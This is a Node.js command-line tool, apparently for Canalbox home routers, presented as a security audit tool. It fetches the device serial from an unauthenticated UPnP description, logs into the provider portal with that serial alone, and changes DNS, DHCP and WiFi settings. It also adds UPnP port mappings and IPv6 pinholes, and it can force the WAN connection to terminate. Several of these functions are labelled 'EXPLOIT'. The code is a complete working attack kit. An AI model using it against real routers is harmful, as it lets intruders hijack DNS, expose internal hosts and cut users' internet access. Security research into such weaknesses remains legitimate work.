const axios = require('axios');
const { wrapper } = require('axios-cookiejar-support');
const tough = require('tough-cookie');
const cheerio = require('cheerio');
const prompt = require('prompt-sync')();
const upnp = require('./upnp_actions.js');

const jar = new tough.CookieJar();
const client = wrapper(axios.create({
  jar,
  withCredentials: true,
}));

const BASE_URL = 'https://my.canalbox.africa';
let SERIAL = null;  // Will be fetched dynamically

// ==================== FONCTIONS ====================

// 0. GET SERIAL NUMBER FROM GATEDESC.XML
async function getSerialNumber() {
  try {
    console.log('\n🔍 Fetching device serial number...');

    const urls = [
      {id:1,url:'http://192.168.1.254:49152/gatedesc.xml',port:49152},
      {id:2,url:'http://192.168.1.254:49153/gatedesc.xml',port:49153}
    ];

    let gateDescXml = null;

    // Try both URLs
    for (const url of urls) {
      try {
        console.log(`   Trying ${url?.port}...`);
        const response = await axios.get(url?.url, { timeout: 5000 });
        gateDescXml = response.data;
        console.log(`   ✅ Found at ${url?.port}`);
        break;
      } catch (err) {
        //console.log(`   ❌ Failed at ${url}`);
        continue;
      }
    }

    if (!gateDescXml) {
      console.log('❌ Could not fetch gatedesc.xml from either URL');
      console.log('❌ Please make sure you are connected to the device network (192.168.x.x)');
      return null;
    }

    // Parse XML to extract serialNumber
    const $ = cheerio.load(gateDescXml, { xmlMode: true });
    const serialNumber = $('serialNumber').first().text().trim();

    if (!serialNumber) {
      console.log('❌ Serial number not found in XML');
      return null;
    }

    console.log(`✅ Device Serial Number: ${serialNumber}\n`);
    return serialNumber;

  } catch (err) {
    console.error('❌ Error fetching serial number:', err.message);
    return null;
  }
}

// 1. LOGIN
async function login() {
  try {
    if (!SERIAL) {
      //SERIAL="ALCLb26ccc9b"
      console.log('❌ Serial number not set. Please fetch it first.');
      return;
    }

    console.log('\n📝 Logging in to Canalbox...');
    console.log(`   Using Serial: ${SERIAL}`);

    // GET /
    await client.get(BASE_URL);

    // GET /login
    const loginPage = await client.get(`${BASE_URL}/login`);
    const $ = cheerio.load(loginPage.data);
    const csrfToken = $('input[name="_csrf_token"]').val();

    if (!csrfToken) {
      console.log('❌ CSRF token not found');
      return;
    }

    // POST /login
    const params = new URLSearchParams();
    params.append('serial', SERIAL);
    params.append('_csrf_token', csrfToken);

    const loginResponse = await client.post(`${BASE_URL}/login`, params, {
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      maxRedirects: 0,
      validateStatus: status => status < 500
    });

    console.log('✅ Login Status:', loginResponse.status);
    if (loginResponse.headers.location) {
      console.log('📍 Redirect to:', loginResponse.headers.location);
    }
  } catch (err) {
    console.error('❌ Login error:', err.message);
  }
}

// 2. GET DEVICE INFO
async function getDeviceInfo() {
  try {
    console.log('\n📊 Fetching device info...');

    const infoPage = await client.get(`${BASE_URL}/info`);
    const $ = cheerio.load(infoPage.data);

    const clean = str => str?.replace(/\u00A0/g, ' ').trim();
    const data = {};

    $('#info .row.mb-3').each((i, el) => {
      const label = clean($(el).find('.highlight').text());
      const value = clean($(el).find('.col-6').last().text());

      if (!label) return;
      data[label] = value || null;
    });

    console.log('\n✅ Device Information:');
    console.table(data);
  } catch (err) {
    console.error('❌ Error fetching device info:', err.message);
  }
}

// 3. GET OFFERS/PLANS
async function getOffers() {
  try {
    console.log('\n🎁 Fetching offers and plans...');

    const offerPage = await client.get(`${BASE_URL}/offer`);
    const $ = cheerio.load(offerPage.data);

    const clean = str => str?.replace(/\u00A0/g, ' ').replace(/\s+/g, ' ').trim();
    const data = {};

    $('#offer .row').each((i, el) => {
      const label = clean($(el).find('.highlight').text());
      let value = clean($(el).find('.col-6').last().text());

      if (!label) return;

      // Special case: status in badge
      if (!value) {
        value = clean($(el).find('.badge').text());
      }

      data[label] = value || null;
    });

    console.log('\n✅ Offers:');
    console.table(data);
  } catch (err) {
    console.error('❌ Error fetching offers:', err.message);
  }
}

// 4. GET LAN CONFIG
async function getLanConfig() {
  try {
    console.log('\n🌐 Fetching LAN configuration...');

    const lanPage = await client.get(`${BASE_URL}/config/lan4`);
    const $ = cheerio.load(lanPage.data);

    const data_lan = {
      dhcpStart: $('#lan4_dhcp_start').val(),
      dhcpEnd: $('#lan4_dhcp_end').val(),
      dns1: $('#lan4_dhcp_dns1').val() || null,
      dns2: $('#lan4_dhcp_dns2').val() || null,
      dhcpEnabled: $('#lan4_dhcp_enable').is(':checked')
    };

    console.log('\n✅ LAN Configuration:');
    console.table(data_lan);
  } catch (err) {
    console.error('❌ Error fetching LAN config:', err.message);
  }
}

// 4b. GET DHCP STATIC RESERVATIONS
async function getDHCPStatic() {
  try {
    console.log('\n📋 Fetching DHCP Static Reservations...\n');

    const lanPage = await client.get(`${BASE_URL}/config/lan4`);
    const $ = cheerio.load(lanPage.data);

    const reservations = [];
    $('#list table tbody tr').each((i, el) => {
      const cells = $(el).find('td');
      if (cells.length >= 3) {
        reservations.push({
          ip: $(cells[0]).text().trim(),
          mac: $(cells[1]).text().trim(),
          updated: $(cells[2]).text().trim()
        });
      }
    });

    if (reservations.length === 0) {
      console.log('✅ No DHCP static reservations found');
      return;
    }

    console.log(`✅ Found ${reservations.length} DHCP Static Reservation(s):\n`);
    reservations.forEach((r, idx) => {
      console.log(`  ${idx + 1}. IP: ${r.ip}`);
      console.log(`     MAC: ${r.mac}`);
      console.log(`     Updated: ${r.updated}\n`);
    });
  } catch (err) {
    console.error('❌ Error fetching DHCP static:', err.message);
  }
}

// 4c. ADD DHCP STATIC RESERVATION
async function addDHCPStatic() {
  try {
    console.log('\n➕ Adding DHCP Static Reservation...');

    const ipAddress = prompt('IP Address to reserve (e.g., 192.168.1.100): ');
    const macAddress = prompt('MAC Address (e.g., 00:11:22:33:44:55): ');

    if (!ipAddress || !macAddress) {
      console.log('❌ IP and MAC are required');
      return;
    }

    // Validate MAC format
    const macRegex = /^([0-9A-Fa-f]{2}[:]){5}([0-9A-Fa-f]{2})$/;
    if (!macRegex.test(macAddress)) {
      console.log('❌ Invalid MAC format. Use: 00:11:22:33:44:55');
      return;
    }

    // Get CSRF token from LAN config page
    const lanPage = await client.get(`${BASE_URL}/config/lan4`);
    const $ = cheerio.load(lanPage.data);
    const csrfToken = $('input[name="dhcp4_static[_token]"]').val();

    if (!csrfToken) {
      console.log('❌ CSRF token not found');
      return;
    }

    console.log('\n📝 DHCP Static Details:');
    console.log(`  IP Address: ${ipAddress}`);
    console.log(`  MAC Address: ${macAddress}`);

    const params = new URLSearchParams();
    params.append('dhcp4_static[address]', ipAddress);
    params.append('dhcp4_static[mac]', macAddress);
    params.append('dhcp4_static[_token]', csrfToken);

    const response = await client.post(`${BASE_URL}/config/add/static`, params, {
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest'
      },
      validateStatus: () => true
    });

    console.log('\n✅ Response Status:', response.status);

    if (response.status === 200 || response.status === 201) {
      console.log('🎉 DHCP Static Reservation ADDED!');
      console.log(`⚠️  Device with MAC ${macAddress} will get IP ${ipAddress}`);
    } else if (response.status === 422) {
      console.log('❌ Validation error:');
      if (response.data?.error) {
        console.log(JSON.stringify(response.data.error, null, 2));
      }
    } else {
      console.log('Response:', response.data);
    }
  } catch (err) {
    console.error('❌ Error adding DHCP static:', err.message);
  }
}

// 4d. UPDATE DNS CONFIG
async function updateDNSConfig() {
  try {
    console.log('\n📡 Updating DNS Configuration...');

    const dns1 = prompt('Primary DNS (DNS 1): ') || '8.8.8.8';
    const dns2 = prompt('Secondary DNS (DNS 2): ') || '1.1.1.1';

    // First, get the current LAN config page to extract CSRF token
    const lanPage = await client.get(`${BASE_URL}/config/lan4`);
    const $ = cheerio.load(lanPage.data);
    const csrfToken = $('input[name="lan4[_token]"]').val();

    if (!csrfToken) {
      console.log('❌ CSRF token not found');
      return;
    }

    console.log('\n📝 DNS Update Details:');
    console.log(`  Primary DNS: ${dns1}`);
    console.log(`  Secondary DNS: ${dns2}`);

    // Get current values to keep them
    const dhcpStart = $('#lan4_dhcp_start').val() || '192.168.1.64';
    const dhcpEnd = $('#lan4_dhcp_end').val() || '192.168.1.253';
    const dhcpEnable = $('#lan4_dhcp_enable').is(':checked') ? '1' : '0';

    // Prepare the request body using URLSearchParams (matches the form structure)
    const params = new URLSearchParams();
    params.append('lan4[dhcp][start]', dhcpStart);
    params.append('lan4[dhcp][end]', dhcpEnd);
    params.append('lan4[dhcp][dns1]', dns1);
    params.append('lan4[dhcp][dns2]', dns2);
    params.append('lan4[dhcp][enable]', dhcpEnable);
    params.append('lan4[_token]', csrfToken);

    const dnsResponse = await client.post(`${BASE_URL}/config/lan4`, params, {
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest'
      },
      validateStatus: () => true
    });

    console.log('\n✅ DNS update status:', dnsResponse.status);
    if (dnsResponse.status === 200 || dnsResponse.status === 400) {
      console.log('🎉 DNS Configuration UPDATED!');
      console.log('⚠️  New DNS servers set for all WiFi clients');
      console.log('   All new connections will use:', dns1, 'and', dns2);
    } else {
      console.log('Response:', dnsResponse.data);
    }
  } catch (err) {
    console.error('❌ Error updating DNS:', err.message);
  }
}

// 5. GET WIFI CONFIG
async function getWifiConfig() {
  try {
    console.log('\n📡 Fetching WiFi configuration...');

    const wifiPage = await client.get(`${BASE_URL}/config/wifi`);
    const $ = cheerio.load(wifiPage.data);

    const wifiData = {
      ssid1: $('#dual_wifi_ssid').val() || null,
      passphrase1: $('#dual_wifi_passphrase').val() ? '••••••••' : null,
      channel1: $('#dual_wifi_one_channel').val() || null,
      power1: $('#dual_wifi_one_power').val() || null,
    };

    console.log('\n✅ WiFi Configuration:');
    console.table(wifiData);
  } catch (err) {
    console.error('❌ Error fetching WiFi config:', err.message);
  }
}

// 6. UPDATE WIFI CONFIG
async function updateWifiConfig() {
  try {
    console.log('\n📡 Updating WiFi configuration...');

    const ssid = prompt('New SSID: ');
    const passphrase = prompt('New Passphrase: ');
    const channel = prompt('Channel (1-13): ') || '3';
    const power = prompt('Power (0-100): ') || '100';

    if (!ssid || !passphrase) {
      console.log('❌ SSID and passphrase are required');
      return;
    }

    // Get WiFi token
    const wifiPage = await client.get(`${BASE_URL}/config/wifi`);
    const $ = cheerio.load(wifiPage.data);
    const wifiToken = $('input[name="dual_wifi[_token]"]').val();

    if (!wifiToken) {
      console.log('❌ WiFi token not found');
      return;
    }

    // POST update
    const wifiParams = new URLSearchParams();
    wifiParams.append('dual_wifi[ssid]', ssid);
    wifiParams.append('dual_wifi[passphrase]', passphrase);
    wifiParams.append('dual_wifi[two][channel]', channel);
    wifiParams.append('dual_wifi[two][power]', power);
    wifiParams.append('dual_wifi[_token]', wifiToken);

    const wifiResponse = await client.post(`${BASE_URL}/config/wifi`, wifiParams, {
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest'
      }
    });

    console.log('✅ WiFi update status:', wifiResponse.status);
  } catch (err) {
    console.error('❌ Error updating WiFi:', err.message);
  }
}

// Helper: Sleep function
function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

// 7. LIST UPnP PORT MAPPINGS
async function listPortMappings() {
  try {
    console.log('\n🌐 Listing All UPnP Port Mappings...\n');

    const mappings = [];
    let index = 0;
    const maxRetries = 3;

    while (index < 50) {
      let retries = 0;
      let success = false;

      while (retries < maxRetries && !success) {
        try {
          const soapRequest = `<?xml version="1.0"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <u:GetGenericPortMappingEntry xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:2">
      <NewPortMappingIndex>${index}</NewPortMappingIndex>
    </u:GetGenericPortMappingEntry>
  </s:Body>
</s:Envelope>`;

          const response = await axios.post(
            'http://192.168.1.254:49152/upnp/control/WANIPConn1',
            soapRequest,
            {
              headers: {
                'Content-Type': 'text/xml; charset="utf-8"',
                'SOAPACTION': '"urn:schemas-upnp-org:service:WANIPConnection:2#GetGenericPortMappingEntry"'
              },
              validateStatus: () => true,
              timeout: 5000
            }
          );

          if (response.status !== 200) {
            break;
          }

          const $ = cheerio.load(response.data, { xmlMode: true });
          const mapping = {
            index: index,
            externalPort: $('NewExternalPort').text(),
            internalPort: $('NewInternalPort').text(),
            internalClient: $('NewInternalClient').text(),
            protocol: $('NewProtocol').text(),
            enabled: $('NewEnabled').text(),
            description: $('NewPortMappingDescription').text()
          };

          if (mapping.externalPort) {
            mappings.push(mapping);
          }

          success = true;
        } catch (err) {
          retries++;
          if (retries < maxRetries) {
            console.log(`   ⏳ Retry ${retries}/${maxRetries} (socket hang up)...`);
            await sleep(500);
          }
        }
      }

      if (!success) {
        break;
      }

      index++;
      await sleep(200);
    }

    console.log(`✅ Found ${mappings.length} Port Mapping(s):\n`);
    mappings.forEach(m => {
      console.log(`  📌 Index ${m.index}:`);
      console.log(`     External: ${m.externalPort}/${m.protocol}`);
      console.log(`     → Internal: ${m.internalClient}:${m.internalPort}`);
      console.log(`     Description: ${m.description}`);
      console.log(`     Enabled: ${m.enabled}\n`);
    });

  } catch (err) {
    console.error('❌ Error listing port mappings:', err.message);
  }
}

// 8. DELETE UPnP PORT MAPPING
async function deletePortMappingUPnP() {
  try {
    console.log('\n🗑️  Deleting UPnP Port Mapping...');

    const externalPort = prompt('External Port to delete (1-65535): ');
    const protocol = prompt('Protocol (TCP/UDP): ') || 'TCP';

    if (!externalPort) {
      console.log('❌ External port is required');
      return;
    }

    console.log('\n📝 Deleting mapping:');
    console.log(`  External Port: ${externalPort}`);
    console.log(`  Protocol: ${protocol}`);

    const soapRequest = `<?xml version="1.0"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <u:DeletePortMapping xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:2">
      <NewRemoteHost></NewRemoteHost>
      <NewExternalPort>${externalPort}</NewExternalPort>
      <NewProtocol>${protocol}</NewProtocol>
    </u:DeletePortMapping>
  </s:Body>
</s:Envelope>`;

    const response = await axios.post(
      'http://192.168.1.254:49152/upnp/control/WANIPConn1',
      soapRequest,
      {
        headers: {
          'Content-Type': 'text/xml; charset="utf-8"',
          'SOAPACTION': '"urn:schemas-upnp-org:service:WANIPConnection:2#DeletePortMapping"'
        },
        validateStatus: () => true
      }
    );

    console.log('\n✅ Response Status:', response.status);
    if (response.status === 200) {
      console.log('🎉 Port Mapping DELETED SUCCESSFULLY!');
      console.log('⚠️  Port', externalPort, 'is no longer exposed');
    } else {
      console.log('❌ Failed:', response.status);
      console.log('Response:', response.data.substring(0, 300));
    }
  } catch (err) {
    console.error('❌ Error deleting port mapping:', err.message);
  }
}

// 9. ADD UPnP PORT MAPPING (EXPLOIT)
async function addPortMappingUPnP() {
  try {
    console.log('\n🌐 Adding UPnP Port Mapping...');

    const externalPort = prompt('External Port (1-65535): ') || '8080';
    const internalPort = prompt('Internal Port (1-65535): ') || '22';
    const internalClient = prompt('Internal IP (e.g., 192.168.1.100): ') || '192.168.1.100';
    const protocol = prompt('Protocol (TCP/UDP): ') || 'TCP';
    const description = prompt('Description: ') || 'Test_Mapping';

    console.log('\n📝 Port Mapping Details:');
    console.log(`  External Port: ${externalPort}`);
    console.log(`  Internal Port: ${internalPort}`);
    console.log(`  Internal Client: ${internalClient}`);
    console.log(`  Protocol: ${protocol}`);

    const soapRequest = `<?xml version="1.0"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <u:AddPortMapping xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:2">
      <NewRemoteHost></NewRemoteHost>
      <NewExternalPort>${externalPort}</NewExternalPort>
      <NewProtocol>${protocol}</NewProtocol>
      <NewInternalPort>${internalPort}</NewInternalPort>
      <NewInternalClient>${internalClient}</NewInternalClient>
      <NewEnabled>1</NewEnabled>
      <NewPortMappingDescription>${description}</NewPortMappingDescription>
      <NewLeaseDuration>0</NewLeaseDuration>
    </u:AddPortMapping>
  </s:Body>
</s:Envelope>`;

    const response = await axios.post(
      'http://192.168.1.254:49152/upnp/control/WANIPConn1',
      soapRequest,
      {
        headers: {
          'Content-Type': 'text/xml; charset="utf-8"',
          'SOAPACTION': '"urn:schemas-upnp-org:service:WANIPConnection:2#AddPortMapping"'
        },
        validateStatus: () => true
      }
    );

    console.log('\n✅ Response Status:', response.status);
    if (response.status === 200) {
      console.log('🎉 Port Mapping ADDED SUCCESSFULLY!');
      console.log('⚠️  WARNING: External port', externalPort, 'now forwards to', internalClient + ':' + internalPort);
    } else {
      console.log('❌ Failed:', response.status);
      console.log('Response:', response.data.substring(0, 300));
    }
  } catch (err) {
    console.error('❌ Error adding port mapping:', err.message);
  }
}

// ==================== MENU ====================

function showMenu() {
  console.clear();
  console.log('\n╔═══════════════════════════════════════════════════════════════════╗');
  console.log('║          🔧 Canalbox Security Audit Tool                          ║');
  console.log('╚═══════════════════════════════════════════════════════════════════╝\n');

  const serialStatus = SERIAL ? `✅ ${SERIAL}` : '❌ Not fetched';
  console.log(`📱 Serial Number: ${serialStatus}\n`);

  console.log('═══════ WEB INTERFACE ═══════');
  console.log('0       Fetch Serial       │ 1       Login');
  console.log('2       Device Info        │ 3       Offers/Plans');
  console.log('4       LAN Config         │ 4b      DHCP Reservations');
  console.log('4c      Add DHCP (EXPLOIT) │ 4d      Update DNS (EXPLOIT)');
  console.log('5       WiFi Config        │ 6       Update WiFi');

  console.log('\n════════ UPnP RECON ════════');
  console.log('7       WAN Info           │ 8       LAN Info');
  console.log('9       Traffic Stats');

  console.log('\n═══════ UPnP MAPPINGS ══════');
  console.log('10      List Mappings      │ 11      Add Mapping (EXPLOIT)');
  console.log('12      Delete Mapping     │ 13      Delete Range');
  console.log('14      Get Specific       │ 15      List All (advanced)');

  console.log('\n════ UPnP DANGEROUS ════');
  console.log('16      Set Conn Type      │ 17      Request Reconnect');
  console.log('18      Force Terminate');

  console.log('\n═════ IPv6 PINHOLES ════');
  console.log('19      Firewall Status    │ 20      Add Pinhole (EXPLOIT)');
  console.log('21      Delete Pinhole     │ 22      Update Lease');
  console.log('23      Get Packets');

  console.log('\n99  Exit\n');
}

async function main() {
  let running = true;

  while (running) {
    showMenu();
    const choice = prompt('Choose action (0-7): ').trim();

    switch (choice) {
      // Web Interface
      case '0':
        SERIAL = await getSerialNumber();
        break;
      case '1':
        await login();
        break;
      case '2':
        await getDeviceInfo();
        break;
      case '3':
        await getOffers();
        break;
      case '4':
        await getLanConfig();
        break;
      case '4b':
        await getDHCPStatic();
        break;
      case '4c':
        await addDHCPStatic();
        break;
      case '4d':
        await updateDNSConfig();
        break;
      case '5':
        await getWifiConfig();
        break;
      case '6':
        await updateWifiConfig();
        break;

      // UPnP Reconnaissance
      case '7':
        await upnp.getWANInfo();
        break;
      case '8':
        await upnp.getLANInfo();
        break;
      case '9':
        await upnp.getTrafficStats();
        break;

      // UPnP Port Mappings
      case '10':
        await listPortMappings();
        break;
      case '11':
        await addPortMappingUPnP();
        break;
      case '12':
        await deletePortMappingUPnP();
        break;
      case '13': {
        const start = prompt('Start Port: ') || '1024';
        const end = prompt('End Port: ') || '65535';
        const proto = prompt('Protocol (TCP/UDP): ') || 'TCP';
        await upnp.deletePortMappingRange(start, end, proto);
        break;
      }
      case '14': {
        const extPort = prompt('External Port: ');
        const proto = prompt('Protocol (TCP/UDP): ') || 'TCP';
        await upnp.getSpecificPortMapping(extPort, proto);
        break;
      }
      case '15': {
        const start = prompt('Start Port: ') || '1024';
        const end = prompt('End Port: ') || '65535';
        const proto = prompt('Protocol (TCP/UDP): ') || 'TCP';
        await upnp.listAllPortMappings(start, end, proto);
        break;
      }

      // Dangerous Actions
      case '16': {
        console.log('\n⚠️ WARNING: This will change the connection type!');
        console.log('  Options: IP_Routed, IP_Bridged, Unconfigured');
        const type = prompt('New Connection Type: ');
        if (type) await upnp.setConnectionType(type);
        break;
      }
      case '17':
        await upnp.requestConnection();
        break;
      case '18':
        const confirm = prompt('⚠️ THIS WILL DISCONNECT INTERNET! Type "YES" to confirm: ');
        if (confirm === 'YES') {
          await upnp.forceTermination();
        } else {
          console.log('❌ Cancelled');
        }
        break;

      // IPv6 Firewall Pinholes
      case '19':
        await upnp.getFirewallStatus();
        break;
      case '20': {
        const remoteHost = prompt('Remote Host (IPv6): ') || '2001:db8::1';
        const remotePort = prompt('Remote Port: ') || '80';
        const internalClient = prompt('Internal Client (IPv6): ') || '::1';
        const internalPort = prompt('Internal Port: ') || '8080';
        const protocol = prompt('Protocol (TCP/UDP): ') || 'TCP';
        const leaseTime = prompt('Lease Time (seconds, max 86400): ') || '3600';
        await upnp.addPinhole(remoteHost, remotePort, internalClient, internalPort, protocol, leaseTime);
        break;
      }
      case '21': {
        const uniqueID = prompt('Pinhole ID to delete: ');
        if (uniqueID) await upnp.deletePinhole(uniqueID);
        break;
      }
      case '22': {
        const uniqueID = prompt('Pinhole ID to update: ');
        const newLeaseTime = prompt('New Lease Time (seconds): ') || '3600';
        if (uniqueID) await upnp.updatePinhole(uniqueID, newLeaseTime);
        break;
      }
      case '23': {
        const uniqueID = prompt('Pinhole ID: ');
        if (uniqueID) await upnp.getPinholePackets(uniqueID);
        break;
      }

      // Exit
      case '99':
        console.log('\n👋 Goodbye!\n');
        running = false;
        break;

      default:
        console.log('❌ Invalid choice. Please try again.');
    }

    if (running) {
      prompt('Press Enter to continue...');
    }
  }

  process.exit(0);
}

// ==================== START ====================

main().catch(err => {
  console.error('Fatal error:', err.message);
  process.exit(1);
});